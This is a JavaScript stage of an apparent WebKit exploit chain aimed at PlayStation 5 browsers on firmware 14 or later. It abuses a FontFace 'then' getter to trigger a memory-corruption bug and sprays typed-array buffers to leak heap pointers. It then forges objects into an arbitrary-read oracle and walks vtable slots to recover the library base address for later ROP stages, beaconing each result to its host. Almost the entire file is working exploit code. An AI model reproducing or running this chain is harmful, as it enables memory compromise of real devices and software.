'use strict';
/* tester-hub stage: vpwalk — "VP + Base Scan".
 *
 * Ported from probes/phase13_webkit/data-gather/probe-modules.html, the
 * capture-verified p691-run3 walk (graded offline by tools/parse_beacons.py;
 * reference fingerprint REF). The memory chain is copied verbatim from that
 * probe; tools/test_tester_hub_stages.py pins the shared chain constants so
 * the two files cannot silently diverge.
 *
 * Hub contract (probes/phase14_rop/tester-hub.html, runProbeStage): the hub
 * loads this as a classic script and expects window.__probeComplete(success,
 * capturedRunToken) per the #329 run-token contract.
 * Beacons use the MOD- prefix with the hub run's UID so one tester session
 * stays one parse unit in the beacon log.
 */

/* Capture the hub run token during initial synchronous execution (#329
   contract): the hub sets window.__probeRunToken before inserting this
   script tag and clears it after onload, so the value must be taken now.
   The old hub signature ignores the extra argument, so the token-passing
   form works under both contract versions. */
var RUN_TOKEN = (typeof window.__probeRunToken !== 'undefined') ? window.__probeRunToken : null;

if (!/PlayStation 5\/1[4-9]/.test(navigator.userAgent)) {
  /* The hub only enables buttons after PS5 14+ verification; this guard is
     for direct /probes/vpwalk.js loads outside the hub. */
  if (typeof window.__probeComplete === 'function') window.__probeComplete(false, RUN_TOKEN);
  throw new Error('blocked');
}

/* Reuse the hub's run UID when present (the hub already beaconed T-LOAD
   under it); mint one only when loaded standalone. */
var UID = (typeof window.UID === 'string' && /^[A-Z0-9]{6}$/.test(window.UID))
  ? window.UID
  : Math.random().toString(36).slice(2, 8).toUpperCase();
var BEACON_URL = location.protocol + '//' + location.host + '/beacon/';

function failStage() {
  if (typeof window.__probeComplete === 'function') window.__probeComplete(false, RUN_TOKEN);
}

/* 'out' exists on the standalone probe page only; on the hub this write is a
   caught no-op and the beacon still goes out. */
var O = document.getElementById('out');

function b(m) { try { O.textContent += '\n' + m; } catch (e) {}
  try { new Image().src = BEACON_URL + 'MOD-' + encodeURIComponent(m) + '?t=' + Date.now() + '&u=' + UID; } catch (e) {} }
function bs(m) { try { var x = new XMLHttpRequest(); x.open('GET', BEACON_URL + 'MOD-' + encodeURIComponent(m) + '?t=' + Date.now() + '&u=' + UID, false); x.send(null); } catch (e) {} }
function hex(x) { return '0x' + x.toString(16); }
function le(v, o) { var x = 0n; for (var k = 7; k >= 0; k--) x = (x << 8n) | BigInt(v[o + k]); return x; }
function put64(u, o, x) { for (var k = 0; k < 8; k++) u[o + k] = Number((x >> BigInt(8 * k)) & 0xFFn); }
function put32(u, o, x) { u[o] = x & 0xFF; u[o + 1] = (x >>> 8) & 0xFF; u[o + 2] = (x >>> 16) & 0xFF; u[o + 3] = (x >>> 24) & 0xFF; }
function readLeHex(h, off) { var s = h.slice(off * 2, off * 2 + 16); if (!/^[0-9a-f]{16}$/.test(s)) return 0n; return BigInt('0x' + s.match(/../g).reverse().join('')); }
function dec(s, lim) { var by = [], q = (s.charAt(0) === '"') ? 1 : 0, e = (s.slice(-1) === '"') ? s.length - 1 : s.length, k = q; while (k < e && by.length < lim) { var ch = s.charAt(k); if (ch === '\\') { k++; var hh = ''; while (k < e && hh.length < 6 && /[0-9a-fA-F]/.test(s.charAt(k))) { hh += s.charAt(k); k++; } if (!hh.length) { if (k < e) { by.push(s.charCodeAt(k)); k++; } } else { if (s.charAt(k) === ' ') k++; var cp = parseInt(hh, 16); if (cp > 255) cp &= 0xFF; by.push(cp); } } else { by.push(s.charCodeAt(k)); k++; } } var h = ''; for (var j = 0; j < by.length; j++) h += ('0' + by[j].toString(16)).slice(-2); return h; }

b('VER-DATA-1');
b('UID-' + UID);
b('UA-' + navigator.userAgent);

var SIZE = 192, K = 1024, fired = false, faces = null;

/* Pre-fault iso-heap */
var PREFAULT = 12000;
window.__pf = [];
for (var pfi = 0; pfi < PREFAULT; pfi++) { window.__pf.push(new Uint8Array(new ArrayBuffer(SIZE))); }
b('PREFAULT-' + PREFAULT);

function start() {
  var vf; try { vf = new FontFace('vf', 'local(Helvetica)', { unicodeRange: 'U+0041' }); } catch (e) { b('NOVF'); failStage(); return; }
  try { document.fonts.add(vf); } catch (e) {}
  try { void vf.loaded; } catch (e) {}
  var fs = document.createElement('style');
  fs.textContent = '@font-face{font-family:v1;src:local(Arial);unicode-range:U+0042;}';
  document.head.appendChild(fs);

  Object.defineProperty(FontFace.prototype, 'then', { configurable: true, get: function () {
    if (fired) return undefined; fired = true;
    try { fs.remove(); } catch (e) {} try { document.fonts.delete(this); } catch (e) {}
    try { document.body.offsetHeight; } catch (e) {}
    window.__sp = [];
    for (var k = 0; k < K; k++) {
      var w = new Uint8Array(new ArrayBuffer(SIZE));
      w[0x82] = 3; w[0] = 0; w[1] = 0; w[2] = 0; w[3] = 0x80;
      var mj = 0x1000 + k; w[4] = mj & 0xFF; w[5] = (mj >> 8) & 0xFF;
      window.__sp.push(w);
    }
    return undefined;
  }, set: function () {} });

  document.fonts.load('1em vf, v1', 'AB').then(function (f) {
    faces = f; b('RES-n' + f.length); setTimeout(phase, 80);
  }, function (e) { b('RJ-' + String(e && e.name)); failStage(); });
  setTimeout(function () { if (!faces) { b('NOFACES'); failStage(); } }, 1500);
}

function phase() {
  var bufs = [], bufl1 = [], L1 = 0n, L2 = 0n;
  for (var i = 0; i < window.__sp.length; i++) {
    var a = le(window.__sp[i], 0x58), c = le(window.__sp[i], 0x68);
    if (a > 0x1000000000n) { bufs.push([window.__sp[i], c]); bufl1.push(a); if (L1 === 0n) { L1 = a; L2 = c; } }
  }
  bs('L1-' + hex(L1)); bs('L2-' + hex(L2));
  if (!bufs.length) { b('NOLEAK'); failStage(); return; }

  /* Forge */
  for (var ib = 0; ib < bufs.length; ib++) { var vb = bufs[ib][0]; vb[0] = 2; put64(vb, 0x08, bufs[ib][1]); vb[0x10] = 0; vb[0x82] = 0; }

  setTimeout(function () {
    for (var i2 = 0; i2 < faces.length; i2++) { try { faces[i2].family = 'zz' + i2; } catch (e) {} }
    setTimeout(function () {
      for (var i3 = 0; i3 < faces.length; i3++) { try { document.fonts.add(faces[i3]); } catch (e) {} }
      setTimeout(function () {
        var fam = null, zi = -1;
        for (var q = 0; q < faces.length; q++) { var r = null; try { r = document.fonts.check('1em zz' + q, 'A'); } catch (e) {} if (r === false) { fam = 'zz' + q; zi = q; break; } }
        if (!fam) { b('NOTIN'); failStage(); return; }

        /* Set ranges for oracle */
        for (var is = 0; is < bufs.length; is++) { bufs[is][0][0x28] = 1; bufs[is][0][0x2C] = 1; }

        var self = 0n, selfFound = false;
        function setR(t) { for (var ir = 0; ir < bufs.length; ir++) put64(bufs[ir][0], 0x20, t); }
        function chk(c) { try { return document.fonts.check('1em ' + fam, String.fromCodePoint(c)) === false; } catch (e) { return null; } }

        /* PH3 oracle scan */
        for (var ip = 0; ip < bufs.length; ip++) { var vp = bufs[ip][0];
          vp[0x82] = 0; vp[0x28] = 1; vp[0x2C] = 1;
          vp[0x38] = 0x00; vp[0x39] = 0x10; vp[0x3A] = 0x00; vp[0x3B] = 0x00;
          vp[0x3C] = 0x00; vp[0x3D] = 0x20; vp[0x3E] = 0x00; vp[0x3F] = 0x00; }

        if (!selfFound) {
          var b2Ref = Math.round((Number((L1 >> 16n) & 0xFFn) + Number((L2 >> 16n) & 0xFFn)) / 2);
          var b2s = []; for (var q5 = 0; q5 < 256; q5++) b2s.push(q5);
          b2s.sort(function (x, y) { return Math.abs(x - b2Ref) - Math.abs(y - b2Ref); });
          var b0a = []; for (var q6 = 0; q6 < 16; q6++) b0a.push(q6 * 16);
          var n3 = 0;
          b('PH3-START');
          for (var i8 = 0; i8 < 1 && !selfFound; i8++) {
            for (var i7 = 0; i7 < b2s.length && !selfFound; i7++) {
              for (var q7 = 0; q7 < 0x7F && !selfFound; q7++) {
                for (var i6 = 0; i6 < b0a.length && !selfFound; i6++) {
                  var sc = BigInt(b0a[i6]) | (BigInt(q7) << 8n) | (BigInt(b2s[i7]) << 16n) | (0x10n << 32n);
                  setR(sc + 0x38n); n3++;
                  if (chk(0x1000) === true && chk(0xFFF) === false && chk(0x2000) === true && chk(0x2001) === false) {
                    self = sc; selfFound = true;
                  }
                  if ((n3 % 512) === 0) b('PH3-' + n3);
                }
              }
            }
          }
        }
        if (!selfFound) { b('NOSELF'); failStage(); return; }
        bs('SELF-' + hex(self));

        /* Walk chain (IHT + W2 + W3 + W4) */
        try { document.fonts.delete(faces[zi]); } catch (e) {}

        function forgeRead(daddr, dlen) {
          for (var ib2 = 0; ib2 < window.__sp.length; ib2++) {
            var vb2 = window.__sp[ib2]; if (!vb2) continue;
            put64(vb2, 0x08, self + 0x70n); vb2[0x10] = 0;
            put32(vb2, 0x30, 4); put32(vb2, 0x34, dlen); put64(vb2, 0x38, daddr); put32(vb2, 0x40, 4);
            vb2[0x44] = 0x7A; vb2[0x45] = 0x7A; vb2[0x46] = 0x71;
            put32(vb2, 0x70, 4); put32(vb2, 0x74, 0x10); vb2[0x78] = 14; vb2[0x79] = 0;
            put64(vb2, 0x7A, self + 0x90n); put32(vb2, 0x90, 3); put32(vb2, 0x94, 72); put64(vb2, 0x98, self + 0x30n);
          }
        }
        function validWalkSlots(VP, S0, S1, S2, S3, S4, S5, S6, S7) {
          var ptrs = [VP, S0, S1, S2, S3, S4, S5, S6, S7];
          for (var vi = 0; vi < ptrs.length; vi++) { if (ptrs[vi] <= 0x100000000n) return false; }
          return S1 === S0 + 0x30n &&
                 S2 === S4 && S2 === S5 &&
                 VP - S0 === 0x1710B78n && VP - S1 === 0x1710B48n &&
                 VP - S2 === 0x324C3D8n && VP - S3 === 0x1710478n &&
                 VP - S6 === 0x1ABA728n && VP - S7 === 0x1710318n;
        }
        function restoreAndForge(snap, daddr, dlen) {
          for (var ib3 = 0; ib3 < window.__sp.length; ib3++) {
            var vb3 = window.__sp[ib3]; if (!vb3) continue;
            for (var dd2 = 0; dd2 < SIZE; dd2++) vb3[dd2] = snap[dd2];
          }
          forgeRead(daddr, dlen);
        }
        function readStyle() { try { return dec(String(faces[zi].style), 128); } catch (e) { return 'ERR'; } }

        var preSnap = new Uint8Array(SIZE);
        for (var ps0 = 0; ps0 < SIZE; ps0++) preSnap[ps0] = bufs[0][0][ps0];

        /* IHT read */
        forgeRead(L1 - 0x10n, 80);
        var cachedHT = ''; try { cachedHT = dec(String(faces[zi].style), 128); } catch (e) {}
        for (var pr0 = 0; pr0 < window.__sp.length; pr0++) { var prv = window.__sp[pr0]; if (!prv) continue; for (var pr1 = 0; pr1 < SIZE; pr1++) prv[pr1] = preSnap[pr1]; }

        var snap2 = preSnap, IM = 0n, FO = 0n, VP = 0n;
        var S0 = 0n, S1 = 0n, S2 = 0n, S3 = 0n, S4 = 0n, S5 = 0n, S6 = 0n, S7 = 0n, S8 = 0n;
        var walkOK = false;

        /* Parse IHT for IM */
        for (var gb = 2; gb < 10; gb++) {
          var hb = cachedHT.slice(gb * 16, gb * 16 + 16);
          if (/^[0-9a-f]{16}$/.test(hb)) {
            var cv = BigInt('0x' + hb.match(/../g).reverse().join(''));
            if (cv > 0x1000000000n && cv < 0xFFFFFFFFFFFFFFFFn) { IM = cv; break; }
          }
        }
        if (IM !== 0n) {
          /* W2: WeakPtrImpl */
          restoreAndForge(snap2, IM + 8n, 16);
          var h2 = readStyle();
          if (/^[0-9a-f]{16}$/.test(h2.slice(0, 16)))
            FO = BigInt('0x' + h2.slice(0, 16).match(/../g).reverse().join(''));

          if (FO > 0x1000000000n) {
            /* W3: client -> VP */
            restoreAndForge(snap2, FO, 32);
            var h3 = readStyle();
            if (/^[0-9a-f]{16}$/.test(h3.slice(0, 16)))
              VP = BigInt('0x' + h3.slice(0, 16).match(/../g).reverse().join(''));

            if (VP > 0x100000000n) {
              /* Yield */
              for (var yr = 0; yr < window.__sp.length; yr++) { var yrv = window.__sp[yr]; if (!yrv) continue; for (var yr2 = 0; yr2 < SIZE; yr2++) yrv[yr2] = snap2[yr2]; }

              /* W4: vtable slots */
              restoreAndForge(snap2, VP, 72);
              var h4 = dec(String(faces[zi].style), 128);
              if (h4.length >= 128) {
                S0 = readLeHex(h4, 0); S1 = readLeHex(h4, 8); S2 = readLeHex(h4, 16);
                S3 = readLeHex(h4, 24); S4 = readLeHex(h4, 32); S5 = readLeHex(h4, 40);
                S6 = readLeHex(h4, 48); S7 = readLeHex(h4, 56); S8 = readLeHex(h4, 64);
                walkOK = validWalkSlots(VP, S0, S1, S2, S3, S4, S5, S6, S7);
              }
            }
          }
        }

        /* Restore */
        for (var rr = 0; rr < window.__sp.length; rr++) { var rrv = window.__sp[rr]; if (!rrv) continue; for (var rr2 = 0; rr2 < SIZE; rr2++) rrv[rr2] = snap2[rr2]; }

        /* Report ALL data. BASE is the probe's assumption, not an independent
           measurement; the offline parser keeps address inference unresolved. */
        var ASSUMED_BASE = walkOK ? VP - 0xC6A1B28n : 0n;
        bs('WALK-ok=' + walkOK);
        bs('VP-' + hex(VP));
        bs('BASE-' + hex(ASSUMED_BASE));
        bs('S0-' + hex(S0)); bs('S1-' + hex(S1)); bs('S2-' + hex(S2));
        bs('S3-' + hex(S3)); bs('S4-' + hex(S4)); bs('S5-' + hex(S5));
        bs('S6-' + hex(S6)); bs('S7-' + hex(S7));

        /* Compute assumption-relative RVAs for comparison only. */
        if (ASSUMED_BASE > 0n) {
          bs('S0_RVA-' + hex(S0 - ASSUMED_BASE));
          bs('S2_RVA-' + hex(S2 - ASSUMED_BASE));
          bs('S6_RVA-' + hex(S6 - ASSUMED_BASE));
          bs('VP_RVA-' + hex(VP - ASSUMED_BASE));
        }

        /* The standalone probe shows its verdict banner here; on the hub the
           element is absent, so report through the hub contract instead. */
        if (walkOK) {
          b('COMPLETE');
        }
        if (typeof window.__probeComplete === 'function') window.__probeComplete(walkOK, RUN_TOKEN);
      }, 60);
    }, 40);
  }, 60);
}

setTimeout(start, 100);
